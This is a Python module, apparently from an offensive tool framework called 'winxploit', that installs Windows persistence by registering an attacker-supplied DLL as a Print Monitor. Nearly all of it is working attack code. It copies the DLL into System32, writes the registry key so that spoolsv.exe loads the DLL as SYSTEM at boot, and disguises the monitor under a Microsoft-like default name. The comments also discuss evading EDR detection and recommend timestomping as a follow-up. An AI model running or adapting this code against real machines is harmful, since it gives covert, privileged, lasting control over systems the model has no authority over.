"""
winxploit.modules.persistence.print_monitor - Print Monitor DLL Persistence
=============================================================================

Establishes persistence by registering a DLL as a Windows Print Monitor.
Print Monitor DLLs are loaded by the Spooler service (``spoolsv.exe``)
at boot, running as ``NT AUTHORITY\\SYSTEM``.

**Mechanism**: Print Monitor DLLs are registered in the registry at:
``HKLM\\SYSTEM\\CurrentControlSet\\Control\\Print\\Monitors\\<MonitorName>``

The ``Driver`` value under the monitor key specifies the DLL.  When the
Spooler service starts, it loads all registered monitor DLLs via
``LoadLibrary()``.  The DLL's ``DllMain`` is called in the context of
``spoolsv.exe`` running as SYSTEM.

OPSEC considerations:
    - **LOW** (detection difficulty): Print monitors are an obscure
      persistence mechanism.  Few EDR products specifically monitor the
      Print\\Monitors registry key.  The DLL runs inside the legitimate
      ``spoolsv.exe`` process as SYSTEM.
    - Registry modification (Sysmon Event ID 13).
    - Module load by spoolsv.exe (Sysmon Event ID 7).

Prerequisites:
    - Local Administrator access.
    - The Spooler service must be running (or set to auto-start).
    - The DLL must be placed in a location accessible by SYSTEM
      (typically ``C:\\Windows\\System32``).

MITRE ATT&CK: T1547.010 (Boot or Logon Autostart Execution: Port Monitors)

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    ModuleResult,
)
from winxploit.utils.locale import sanitize_command_arg

# ---------------------------------------------------------------------------
# Constants
# ---------------------------------------------------------------------------

_MONITORS_KEY = r"HKLM\SYSTEM\CurrentControlSet\Control\Print\Monitors"


class PrintMonitorPersistence(BaseModule):
    """Establish persistence by registering a Print Monitor DLL.

    Registers a new print monitor in the registry that causes the Spooler
    service (``spoolsv.exe``) to load the attacker's DLL at boot.  The DLL
    executes as ``NT AUTHORITY\\SYSTEM``.

    Workflow:
        1. Verify Administrator privileges and Spooler service status.
        2. Copy the DLL to System32 (if not already there).
        3. Create the monitor registry key.
        4. Set the ``Driver`` value to the DLL filename.
        5. Optionally restart the Spooler service to trigger immediate load.
        6. Verify the monitor registration.
        7. Record artifacts for cleanup.
    """

    # -- Module metadata ----------------------------------------------------

    name = "persistence/print_monitor"
    description = (
        "Register a Print Monitor DLL loaded by the Spooler service "
        "(spoolsv.exe) at boot as NT AUTHORITY\\SYSTEM"
    )
    authors = ["Hackchive Labs"]
    references = [
        "https://attack.mitre.org/techniques/T1547/010/",
        "https://docs.microsoft.com/en-us/windows/win32/printdocs/addmonitor",
        "https://www.ired.team/offensive-security/persistence/t1547.010-port-monitors",
    ]
    mitre_attack = ["T1547.010"]
    target_os = ["Windows"]
    required_privileges = ["Administrator"]
    required_access = RequiredAccess.LOCAL_SHELL
    opsec_rating = OpsecRating.LOW
    opsec_artifacts = [
        "Registry key creation/modification under Print\\Monitors (Sysmon Event ID 12/13)",
        "DLL file in C:\\Windows\\System32 (Sysmon Event ID 11)",
        "Module load by spoolsv.exe (Sysmon Event ID 7)",
    ]
    reliability = Reliability.STABLE
    cleanup_supported = True

    # -- Internal state -----------------------------------------------------

    _monitor_created: bool
    _monitor_name: str
    _dll_copied: bool
    _system32_dll_path: str

    def __init__(self) -> None:
        self._monitor_created = False
        self._monitor_name = ""
        self._dll_copied = False
        self._system32_dll_path = ""
        super().__init__()

    # -- Options ------------------------------------------------------------

    def _register_options(self) -> None:
        self.register_option(
            name="SESSION",
            description="Session to use for execution",
            option_type=OptionType.INTEGER,
            required=True,
            default=1,
        )
        self.register_option(
            name="MONITOR_NAME",
            description="Name for the print monitor",
            option_type=OptionType.STRING,
            required=True,
            default="Microsoft Shared Fax Monitor",
        )
        self.register_option(
            name="DLL_PATH",
            description="Full path to the monitor DLL on the target",
            option_type=OptionType.PATH,
            required=True,
        )

    # ======================================================================
    # Lifecycle
    # ======================================================================

    async def check(self, session: Any) -> CheckResult:
        """Pre-flight checks for Print Monitor persistence.

        Validates:
            1. Target is Windows.
            2. Administrator privileges.
            3. Spooler service is running.
            4. Monitor name is not already registered.
        """
        monitor_name = self.get_option("MONITOR_NAME")

        try:
            stdout, _, rc = await self._exec(session, "ver")
            if rc != 0 or "windows" not in stdout.lower():
                return CheckResult.not_vulnerable(
                    details="Target does not appear to be Windows"
                )

            is_admin = await self._is_admin(session)
            if not is_admin:
                return CheckResult.not_vulnerable(
                    details="Print Monitor persistence requires Administrator privileges"
                )

            # Spooler service check
            stdout, _, rc = await self._exec(
                session, 'sc query spooler 2>nul'
            )
            if rc != 0 or "RUNNING" not in stdout.upper():
                return CheckResult(
                    vulnerable=True,
                    confidence=0.7,
                    details=(
                        "Spooler service is not currently running -- "
                        "monitor will load when the service starts"
                    ),
                )

            # Check for existing monitor with same name
            monitor_key = f"{_MONITORS_KEY}\\{monitor_name}"
            stdout, _, rc = await self._exec(
                session, f'reg query "{monitor_key}" 2>nul'
            )
            if rc == 0:
                return CheckResult(
                    vulnerable=True,
                    confidence=0.8,
                    details=(
                        f"Monitor '{monitor_name}' already exists -- "
                        "will overwrite"
                    ),
                )

            return CheckResult.likely_vulnerable(
                confidence=0.95,
                details=(
                    f"Print Monitor persistence available -- Administrator "
                    f"access confirmed, Spooler running, name "
                    f"'{monitor_name}' is free"
                ),
            )

        except Exception as exc:
            return CheckResult.not_vulnerable(
                details=f"Check failed: {exc}"
            )

    async def run(self, session: Any) -> ModuleResult:
        """Register the Print Monitor DLL for persistence.

        Steps:
            1. Verify privileges and Spooler service.
            2. Copy DLL to System32 (required for spoolsv.exe loading).
            3. Create the monitor registry key.
            4. Set the Driver value.
            5. Optionally restart Spooler for immediate loading.
            6. Verify the registration.
            7. Record artifacts.
        """
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        artifacts: list[Artifact] = []

        output_lines.append("=" * 70)
        output_lines.append("  Persistence -- Print Monitor DLL")
        output_lines.append("=" * 70)
        output_lines.append("")

        try:
            self.ensure_valid()
        except Exception as exc:
            return ModuleResult.failure(error=str(exc))

        monitor_name = self.get_option("MONITOR_NAME")
        dll_path = self.get_option("DLL_PATH")

        # Sanitize user-provided inputs to prevent command injection
        try:
            monitor_name = sanitize_command_arg(monitor_name)
            dll_path = sanitize_command_arg(dll_path)
        except ValueError as exc:
            return ModuleResult.failure(
                error=f"Input validation failed: {exc}"
            )

        self._monitor_name = monitor_name
        dll_filename = dll_path.rsplit("\\", 1)[-1]
        system32_path = f"C:\\Windows\\System32\\{dll_filename}"
        monitor_key = f"{_MONITORS_KEY}\\{monitor_name}"

        output_lines.append(f"[*] Monitor name   : {monitor_name}")
        output_lines.append(f"[*] DLL source     : {dll_path}")
        output_lines.append(f"[*] DLL filename   : {dll_filename}")
        output_lines.append(f"[*] System32 path  : {system32_path}")
        output_lines.append(f"[*] Registry key   : {monitor_key}")
        output_lines.append("")

        try:
            # Admin check
            output_lines.append("[*] Verifying Administrator privileges ...")
            is_admin = await self._is_admin(session)
            if not is_admin:
                return ModuleResult.failure(
                    error="Print Monitor persistence requires Administrator privileges",
                    output="\n".join(output_lines),
                )
            output_lines.append("[+] Administrator privileges confirmed")
            output_lines.append("")

            # Verify source DLL
            output_lines.append("[*] Checking source DLL ...")
            stdout, _, rc = await self._exec(
                session,
                f'if exist "{dll_path}" (echo EXISTS) else (echo MISSING)',
            )
            if "MISSING" in stdout.upper():
                return ModuleResult.failure(
                    error=f"Monitor DLL not found at {dll_path}",
                    output="\n".join(output_lines),
                )
            output_lines.append(f"[+] Source DLL confirmed: {dll_path}")
            output_lines.append("")

            # Copy DLL to System32 (spoolsv.exe needs it there)
            output_lines.append("[*] Copying DLL to System32 ...")
            if dll_path.lower() != system32_path.lower():
                stdout, stderr, rc = await self._exec(
                    session,
                    f'copy /y "{dll_path}" "{system32_path}"',
                )
                if rc != 0:
                    error_detail = stderr.strip() or stdout.strip()
                    return ModuleResult.failure(
                        error=f"Failed to copy DLL to System32: {error_detail}",
                        output="\n".join(output_lines),
                    )
                self._dll_copied = True
                self._system32_dll_path = system32_path
                output_lines.append(f"[+] DLL copied to {system32_path}")

                artifacts.append(
                    Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=system32_path,
                        action=ArtifactAction.UPLOADED,
                        cleanup_command=f'del /f /q "{system32_path}"',
                        description=f"Print monitor DLL in System32: {dll_filename}",
                    )
                )
            else:
                output_lines.append("[*] DLL already in System32")
            output_lines.append("")

            # Create monitor registry key
            output_lines.append("[*] Creating monitor registry key ...")
            _, stderr, rc = await self._exec(
                session,
                f'reg add "{monitor_key}" /v "Driver" '
                f'/t REG_SZ /d "{dll_filename}" /f',
            )
            if rc != 0:
                error_detail = stderr.strip()
                return ModuleResult.failure(
                    error=f"Failed to create monitor key: {error_detail}",
                    output="\n".join(output_lines),
                )

            self._monitor_created = True
            output_lines.append(f"[+] Monitor '{monitor_name}' registered")

            artifacts.append(
                Artifact(
                    artifact_type=ArtifactType.REGISTRY,
                    path=monitor_key,
                    action=ArtifactAction.CREATED,
                    cleanup_command=f'reg delete "{monitor_key}" /f',
                    description=(
                        f"Print Monitor registry key: {monitor_name} -> "
                        f"{dll_filename}"
                    ),
                )
            )
            output_lines.append("")

            # Verify
            output_lines.append("[*] Verifying monitor registration ...")
            stdout, _, rc = await self._exec(
                session, f'reg query "{monitor_key}" 2>nul'
            )
            if rc == 0 and dll_filename.lower() in stdout.lower():
                output_lines.append("[+] Monitor registration verified")
            else:
                output_lines.append(
                    "[!] Could not verify registration (may still be active)"
                )
            output_lines.append("")

            # Check Spooler status
            stdout, _, rc = await self._exec(
                session, 'sc query spooler 2>nul'
            )
            if "RUNNING" in stdout.upper():
                output_lines.append(
                    "[*] Spooler service is running -- DLL will load "
                    "on next Spooler restart or reboot"
                )
            else:
                output_lines.append(
                    "[*] Spooler service is not running -- DLL will "
                    "load when the Spooler starts"
                )
            output_lines.append("")

            # Summary
            output_lines.append("[*] Persistence summary:")
            output_lines.append(f"    Monitor : {monitor_name}")
            output_lines.append(f"    DLL     : {system32_path}")
            output_lines.append("    Trigger : Spooler service start (boot)")
            output_lines.append("    Context : NT AUTHORITY\\SYSTEM (spoolsv.exe)")
            output_lines.append(f"    Cleanup : reg delete \"{monitor_key}\" /f")

        except Exception as exc:
            return ModuleResult.failure(
                error=f"Print Monitor persistence failed: {exc}",
                output="\n".join(output_lines),
            )

        output_lines.append("")
        output_lines.append("=" * 70)
        output_lines.append("  PERSISTENCE INSTALLED")
        output_lines.append("=" * 70)

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "technique": "print_monitor",
                "monitor_name": monitor_name,
                "dll_filename": dll_filename,
                "dll_path": system32_path,
                "registry_key": monitor_key,
            },
            artifacts_created=artifacts,
            mitre_techniques_used=["T1547.010"],
            next_recommended=[
                "persistence/lsa_security_package",
                "persistence/netsh_helper",
                "evasion/timestomp",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def cleanup(self, session: Any) -> bool:
        """Remove the Print Monitor registration and DLL to undo persistence.

        Returns ``True`` if all cleanup actions succeeded.
        """
        success = True

        try:
            # Delete monitor registry key
            if self._monitor_created and self._monitor_name:
                monitor_key = f"{_MONITORS_KEY}\\{self._monitor_name}"
                _, _, rc = await self._exec(
                    session, f'reg delete "{monitor_key}" /f'
                )
                if rc == 0:
                    self._monitor_created = False
                else:
                    success = False

            # Delete DLL from System32
            if self._dll_copied and self._system32_dll_path:
                _, _, rc = await self._exec(
                    session,
                    f'del /f /q "{self._system32_dll_path}"',
                )
                if rc == 0:
                    self._dll_copied = False
                else:
                    success = False

            return success
        except Exception:
            return False

    # ======================================================================
    # Internal helpers
    # ======================================================================

    async def _exec(self, session: Any, command: str) -> tuple[str, str, int]:
        """Execute a command and return ``(stdout, stderr, return_code)``."""
        result = await session.execute(command)
        if hasattr(result, "stdout"):
            return (
                result.stdout or "",
                getattr(result, "stderr", "") or "",
                getattr(result, "return_code", 0),
            )
        return (str(result) if result else "", "", 0)

    async def _is_admin(self, session: Any) -> bool:
        """Return ``True`` if the session has Administrator access."""
        stdout, _, rc = await self._exec(session, "whoami /groups")
        if rc != 0:
            return False
        return (
            "S-1-5-32-544" in stdout
            and "high mandatory level" in stdout.lower()
        ) or "system mandatory level" in stdout.lower()
